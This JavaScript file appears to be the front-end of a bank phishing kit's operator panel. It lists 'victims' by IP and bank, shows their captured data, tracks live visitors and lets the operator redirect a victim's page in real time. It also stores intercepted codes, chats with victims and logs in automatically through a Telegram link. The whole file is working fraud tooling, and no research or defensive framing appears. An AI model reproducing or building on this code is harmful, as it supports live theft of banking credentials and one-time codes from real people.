/* panel.js — client du panneau statique (Vercel) */
(function () {
  'use strict';
  var api = function (what, opts) {
    var url = '/api/panel?what=' + encodeURIComponent(what);
    if (opts && opts.query) url += '&' + opts.query;
    return fetch(url, Object.assign({ headers: { 'Content-Type': 'application/x-www-form-urlencoded' } }, opts))
      .then(function (r) { return r.json().catch(function () { return null; }); });
  };
  var body = function (form) { return new URLSearchParams(new FormData(form)).toString(); };
  var el = function (id) { return document.getElementById(id); };
  var esc = function (v) {
    return String(v === null || v === undefined ? '' : v).replace(/[&<>"]/g, function (c) {
      return ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' })[c];
    });
  };
  var results = function (obj) {
    var out = Object.keys(obj || {}).map(function (k) {
      return '<span class="badge text-bg-info">' + esc(k) + '</span>: ' + esc(obj[k]) + ' ';
    }).join('');
    return out || '<span class="text-muted">No data yet</span>';
  };

  var page = location.pathname.split('/').pop().replace('.html', '');

  document.addEventListener('DOMContentLoaded', function () {
    if (el('plLogout')) {
      el('plLogout').addEventListener('click', function (e) {
        e.preventDefault();
        api('logout').then(function () { location.href = '/hwk/login.html'; });
      });
    }

    if (page === 'login' || page === 'index' || page === '') {
      var form = el('plLogin');
      if (!form) { location.href = '/hwk/login.html'; return; }
      var firstRun = false;
      api('firstrun').then(function (d) {
        if (!d || !d.needsAdmin) return;
        firstRun = true;
        el('plMsg').innerHTML = '<div class="alert alert-info">Aucun compte : créez le premier administrateur.</div>';
        var btn = form.querySelector('button');
        if (btn) btn.textContent = 'CREATE ADMIN';
      });
      form.addEventListener('submit', function (e) {
        e.preventDefault();
        var go = function () {
          api('login', { method: 'POST', body: body(form) }).then(function (d) {
            if (d && d.ok) location.href = '/hwk/dashboard.html';
            else el('plMsg').innerHTML = '<div class="alert alert-danger">Error!</div>';
          });
        };
        if (!firstRun) return go();
        api('signup', { method: 'POST', body: body(form) }).then(go);
      });
      return;
    }

    /* lien signé (bouton Telegram) : session ouverte avant le contrôle `me` */
    var q = new URLSearchParams(location.search);
    var boot = Promise.resolve();
    if (q.get('k')) {
      boot = api('auto', { query: 'ip=' + encodeURIComponent(q.get('ip') || '') + '&k=' + encodeURIComponent(q.get('k')) });
    }

    boot.then(function () {
      api('me').then(function (me) {
        if (!me || !me.id) { location.href = '/hwk/login.html'; return; }
        if (page === 'dashboard') dashboard();
        if (page === 'victims') victims();
        if (page === 'visitors') visitors();
        if (page === 'users') users();
        if (page === 'user') victim(q.get('ip'));
      });
    });
  });

  function dashboard() {
    var load = function () {
      api('dash').then(function (d) {
        if (!d) return;
        el('plStats').innerHTML = [['Victims', d.victims], ['Online', d.online], ['Offline', d.offline], ['Records', d.records]]
          .map(function (s) {
            return '<div class="col-6 col-lg-3"><div class="stat-card"><div class="num">' + s[1] + '</div>'
              + '<div class="lbl">' + s[0] + '</div></div></div>';
          }).join('');
        el('plRecent').innerHTML = (d.recent || []).map(function (r) {
          return '<tr><td><a href="/hwk/user.html?ip=' + encodeURIComponent(r.ip) + '">' + esc(r.ip) + '</a></td>'
            + '<td><span class="badge bg-secondary">' + esc(r.bnk) + '</span></td>'
            + '<td class="small">' + results(r.results) + '</td></tr>';
        }).join('') || '<tr><td class="text-muted">Aucun dossier</td></tr>';
      });
    };
    load(); setInterval(load, 5000);
    el('plClear').addEventListener('click', function () {
      if (confirm('Delete ALL victims?')) api('clear', { method: 'POST' }).then(load);
    });
  }
  function victims() {
    api('victims').then(function (d) {
      el('plVictims').innerHTML = ((d && d.list) || []).map(function (v) {
        return '<tr><td>' + (v.online ? '<span class="badge bg-success">online</span>' : '<span class="badge bg-danger">offline</span>') + '</td>'
          + '<td><a href="/hwk/user.html?ip=' + encodeURIComponent(v.ip) + '">' + esc(v.ip) + '</a></td>'
          + '<td><span class="badge bg-secondary">' + esc(v.bnk) + '</span></td>'
          + '<td class="small">' + results(v.results) + '</td>'
          + '<td><button class="btn btn-sm btn-outline-danger" data-del="' + esc(v.ip) + '">&times;</button></td></tr>';
      }).join('') || '<tr><td class="text-muted">Aucun dossier</td></tr>';
      el('plVictims').querySelectorAll('[data-del]').forEach(function (btn) {
        btn.addEventListener('click', function () {
          api('delta', { method: 'POST', body: 'ip=' + encodeURIComponent(btn.dataset.del) }).then(victims);
        });
      });
    });
  }

  function visitors() {
    api('visitors').then(function (d) {
      el('plVisitors').innerHTML = ((d && d.list) || []).map(function (v) {
        return '<tr><td>' + (v.online ? '<span class="badge bg-success">online</span>' : '<span class="badge bg-danger">offline</span>') + '</td>'
          + '<td>' + esc(v.ip) + '</td><td>' + esc(v.page) + '</td></tr>';
      }).join('') || '<tr><td class="text-muted">Aucun visiteur</td></tr>';
    });
  }

  function users() {
    var load = function () {
      api('users').then(function (d) {
        el('plUsers').innerHTML = ((d && d.list) || []).map(function (u) {
          return '<tr><td>' + u.id + '</td><td>' + esc(u.username) + '</td>'
            + '<td>' + (Number(u.role) === 1 ? '<span class="badge bg-success">admin</span>' : 'user') + '</td>'
            + '<td><button class="btn btn-sm btn-outline-danger" data-user="' + u.id + '">&times;</button></td></tr>';
        }).join('');
        el('plUsers').querySelectorAll('[data-user]').forEach(function (btn) {
          btn.addEventListener('click', function () {
            api('removeuser', { method: 'POST', body: 'id=' + btn.dataset.user }).then(load);
          });
        });
      });
    };
    load();
    el('plUser').addEventListener('submit', function (e) {
      e.preventDefault();
      api('createuser', { method: 'POST', body: body(e.target) }).then(function () { e.target.reset(); load(); });
    });
  }
  function victim(ip) {
    if (!ip) { el('plVictim').textContent = 'IP manquante'; return; }
    var token = '';
    var load = function () {
      api('user', { query: 'ip=' + encodeURIComponent(ip) }).then(function (d) {
        if (!d) return;
        token = d.token || '';
        el('plVictim').innerHTML =
          '<div class="alert alert-success py-1 px-2 small d-none" id="plFlash"></div>'
          + '<div class="card mb-3"><div class="card-header d-flex justify-content-between">'
          + '<span><b>' + esc(d.ip) + '</b> <span class="badge bg-secondary">' + esc(d.bnk) + '</span></span>'
          + '<span>' + (d.online ? '<span class="badge bg-success">online</span>' : '<span class="badge bg-danger">offline</span>') + '</span></div>'
          + '<div class="card-body"><div class="small">' + results(d.results) + '</div>'
          + '<div class="mt-3" id="plControls">' + d.controls + '</div></div></div>'
          + '<div class="card mb-3"><div class="card-header">Codes</div><div class="card-body">'
          + '<div class="row g-2"><div class="col-4"><input class="form-control form-control-sm" id="plCode" placeholder="code 1" value="' + esc(d.codes.code || '') + '"></div>'
          + '<div class="col-4"><input class="form-control form-control-sm" id="plCode2" placeholder="code 2" value="' + esc(d.codes.code2 || '') + '"></div>'
          + '<div class="col-4"><input class="form-control form-control-sm" id="plCode3" placeholder="n°" value="' + esc(d.codes.code3 || '') + '"></div></div>'
          + '<button class="btn btn-sm btn-primary mt-2" id="plSave">Save</button>'
          + '<div class="mt-3" id="plChat"></div></div></div>';
        el('plControls').querySelectorAll('[data-to]').forEach(function (btn) {
          btn.addEventListener('click', function () {
            var flash = el('plFlash');
            api('to', { method: 'POST', body: 'ip=' + encodeURIComponent(ip) + '&to=' + btn.dataset.to + '&tok=' + encodeURIComponent(token) })
              .then(function () {
                if (!flash) return;
                flash.textContent = '→ ' + btn.dataset.to + ' envoyé au visiteur';
                flash.classList.remove('d-none');
                setTimeout(load, 1500);
              });
          });
        });
        el('plSave').addEventListener('click', function () {
          api('codes', {
            method: 'POST',
            body: 'ip=' + encodeURIComponent(ip) + '&code=' + encodeURIComponent(el('plCode').value)
              + '&code2=' + encodeURIComponent(el('plCode2').value) + '&code3=' + encodeURIComponent(el('plCode3').value),
          });
        });
        api('chat', { query: 'ip=' + encodeURIComponent(ip) }).then(function (c) {
          el('plChat').innerHTML = ((c && c.list) || []).map(function (m) {
            return '<div class="small"><span class="badge ' + (m.dir === 'a' ? 'bg-primary' : 'bg-secondary') + '">'
              + (m.dir === 'a' ? 'you' : 'victim') + '</span> ' + esc(m.msg || '[image]') + '</div>';
          }).join('') || '<span class="text-muted small">aucun message</span>';
        });
      });
    };
    load(); setInterval(load, 6000);
  }
})();
